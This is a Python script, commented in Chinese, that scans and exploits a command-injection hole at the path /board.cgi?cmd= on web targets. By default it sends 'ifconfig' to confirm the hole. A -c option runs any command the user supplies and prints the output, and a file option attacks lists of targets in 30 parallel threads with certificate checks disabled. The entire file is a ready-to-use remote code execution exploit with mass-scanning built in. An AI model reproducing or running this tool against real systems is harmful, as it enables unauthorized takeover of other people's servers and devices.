import os
import textwrap
from multiprocessing.dummy import Pool
import requests
import argparse
from colorama import init, Fore, Style
import warnings
import urllib3

# 抑制警告
warnings.filterwarnings("ignore")
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 初始化colorama
init(autoreset=True)

# 全局请求头
headers = {
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/59.0.2346.18 Safari/537.36'
}


def main(url, file_path, cmd=None):
    if file_path:
        scan_more_url(file_path, cmd=cmd)
    elif url:
        if not url.startswith(('http://', 'https://')):
            url = f"http://{url}"
        scan_one_url(url, cmd)
    else:
        print(Fore.RED + "错误：请提供URL或文件路径")


def scan_one_url(target_url, cmd=None):
    """检测命令执行漏洞（优化版：适配多种命令输出）"""
    # 构建请求路径
    if cmd is None:
        # 默认检测命令（使用ifconfig但不依赖特定字符）
        path = "/board.cgi?cmd=ifconfig"
        is_detection = True
    else:
        # 执行指定命令（增强编码处理特殊字符）
        path = f"/board.cgi?cmd={requests.utils.quote(cmd, safe='')}"
        is_detection = False

    full_url = f"{target_url.rstrip('/')}{path}"
    # 获取默认页面（无命令时的响应，用于对比）
    default_url = f"{target_url.rstrip('/')}/board.cgi"

    try:
        # 获取默认页面内容（用于判断命令是否生效）
        default_resp = requests.get(
            default_url,
            headers=headers,
            verify=False,
            timeout=10,
            allow_redirects=True
        )
        default_content = default_resp.text.strip()

        # 执行命令请求

        response = requests.get(
            full_url,
            headers=headers,
            verify=False,
            timeout=15,
            allow_redirects=True
        )

        if response.status_code != 200:
            print(Fore.RED + f"[-] 请求失败: {target_url} - 状态码: {response.status_code}")
            return False

        cmd_output = response.text.strip()

        # 核心判断：命令输出与默认页面不同则认为执行成功
        if cmd_output != default_content:
            if is_detection:
                print(Fore.GREEN + f"[+] 命令执行漏洞存在: {target_url}")
                print(Fore.CYAN + "检测输出（前500字符）:")
                print(Fore.WHITE + textwrap.fill(cmd_output[:500], width=80))
                print(Fore.GREEN + f"[+] 使用 -c '命令' 参数执行任意命令")
            else:
                print(Fore.GREEN + f"[+] 命令执行成功: {target_url}")
                print(Fore.WHITE + "命令输出:")
                print(Fore.WHITE + cmd_output)
            return True
        else:
            # 输出与默认页面一致，可能未执行成功
            if is_detection:
                print(Fore.RED + f"[-] 未检测到漏洞: {target_url}")
            else:
                print(Fore.RED + f"[-] 命令执行无有效输出: {target_url}")
            return False

    except requests.exceptions.Timeout:
        print(Fore.YELLOW + f"[超时]: {target_url}")
    except requests.exceptions.ConnectionError:
        print(Fore.YELLOW + f"[连接失败]: {target_url}")
    except Exception as e:
        print(Fore.YELLOW + f"[错误]: {target_url} - {str(e)}")

    return False


def scan_more_url(file_path, threads=30, cmd=None):
    try:
        if not os.path.exists(file_path):
            print(Fore.RED + f"文件不存在: {file_path}")
            return

        with open(file_path, 'r', encoding='utf-8') as f:
            urls = [line.strip() for line in f if line.strip()]

        # 处理URL格式
        processed_urls = []
        for url in urls:
            if not url.startswith(('http://', 'https://')):
                url = 'http://' + url
            processed_urls.append(url)

        # 多线程扫描（传递cmd参数）
        with Pool(min(threads, len(processed_urls))) as pool:
            pool.map(lambda url: scan_one_url(url, cmd), processed_urls)

    except FileNotFoundError:
        print(Fore.RED + f"文件不存在: {file_path}")
    except UnicodeDecodeError:
        print(Fore.RED + f"文件编码错误: {file_path}（请使用UTF-8编码）")
    except Exception as e:
        print(Fore.RED + f"文件处理错误: {file_path} - {str(e)}")


if __name__ == '__main__':
    banner = Fore.MAGENTA + """
    命令执行漏洞扫描工具
    检测路径: /board.cgi?cmd=
    """ + Style.RESET_ALL
    print(banner)

    parser = argparse.ArgumentParser(
        description='命令执行漏洞扫描工具',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent('''示例:
    python scanner.py -u http://target.com          # 单个目标检测
    python scanner.py -u http://target.com -c "id"  # 执行指定命令
    python scanner.py -r targets.txt                # 批量检测目标
    '''))
    parser.add_argument("-u", "--url", dest="url", type=str, help="单个目标URL")
    parser.add_argument("-r", "--file", dest="file", type=str, help="批量目标文件路径")
    parser.add_argument("-c", "--cmd", dest="cmd", type=str, help="要执行的命令")

    args = parser.parse_args()
    main(args.url, args.file, args.cmd)